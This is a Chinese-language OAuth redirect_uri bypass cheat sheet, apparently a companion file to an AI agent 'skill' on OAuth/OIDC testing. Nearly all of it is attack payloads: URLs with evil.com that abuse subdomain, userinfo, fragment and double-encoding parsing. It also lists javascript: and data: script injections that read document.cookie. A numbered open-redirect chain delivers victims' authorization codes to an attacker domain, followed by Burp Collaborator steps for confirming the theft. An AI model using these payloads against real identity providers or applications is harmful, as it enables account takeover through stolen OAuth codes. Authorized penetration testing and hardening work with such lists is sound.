# redirect_uri 绕过变体大全

本文件是 [oauth-oidc SKILL.md](../SKILL.md) 的 redirect_uri 实战绕过速查。

## 1. 前缀/子域类

白名单只 `https://app.target.com`：

```
https://app.target.com.evil.com                # 子域借用（DNS）
https://evil.com/app.target.com                # 路径借用
https://app.target.com@evil.com                # 用户信息段
https://app.target.com%40evil.com              # 编码 @
https://app.target.com:80@evil.com             # 端口+用户信息
https://app.target.com\@evil.com               # 反斜杠（部分解析器）
https://app.target.com.#@evil.com              # 片段
https://app.target.com#@evil.com               # 片段2
```

## 2. 路径/参数类

白名单只匹配前缀：
```
https://app.target.com/redirect?next=https://evil.com   # 开放重定向链（最常见真实链）
https://app.target.com/callback?code=STOLEN&redirect_uri=https://evil.com
https://app.target.com/../../evil
```

## 3. 协议宽松

```
redirect_uri=javascript:alert(document.cookie)
redirect_uri=data:text/html,<script>alert(1)</script>
redirect_uri=//evil.com                              # 协议相对
redirect_uri=http://app.target.com                    # 降级 HTTP
```

## 4. 编码/双重编码

```
https://app.target.com%23.evil.com                   # 编码 #
https://app.target.com%2F%2E%2E%2Fevil
https://app.target.com%2540evil.com                  # 双重编码
```

## 5. 各 IdP 实现差异（历史）

| IdP | 历史弱匹配 | 修复版本参考 |
|---|---|---|
| Google | 子域前缀匹配 | 已修（精确白名单） |
| GitHub | redirect_uri 路径前缀 | 已修 |
| Facebook | 前缀匹配 + 路径参数 | 已收紧 |
| Azure AD | 应用注册白名单，曾支持通配 | 收紧但仍可配错 |
| Okta | client redirect_uris 列表，精确匹配 | 易配错 |
| Auth0 | 精确 + 通配可配 | 通配配错即漏洞 |
| Keycloak | redirectUri exact/regex，易配 regex 弱 | 取决于配置 |
| Authing/国内 IdP | 多前缀匹配，常见弱 | 看版本 |

## 6. 配合开放重定向（关键真实链）

target 自身开放重定向是 redirect_uri 攻击的放大器：
1. 找 target 的开放重定向：`https://target.com/redirect?next=URL`
2. 该路径在 redirect_uri 白名单内
3. authorize?redirect_uri=https://target.com/redirect?next=https://evil.com
4. 受害者点链接 → IdP 把 code 发到 target/redirect → target 转 evil.com?code=...
5. attacker 收 code

**优先找开放重定向**——比子域借用成功率高（不用注册域名）。

## 7. 实测手法

- 用 Burp 改 authorize 请求的 redirect_uri，看 302 Location 是否含 code 且指向你的域。
- 用 Collaborator/Burp Collaborator 收 OOB 回连（确认 code 真到了你域）。
- 别忘了 redirect_uri 与实际 302 跳转分离校验的情况（IdP 验了 redirect_uri 但 302 改写）。
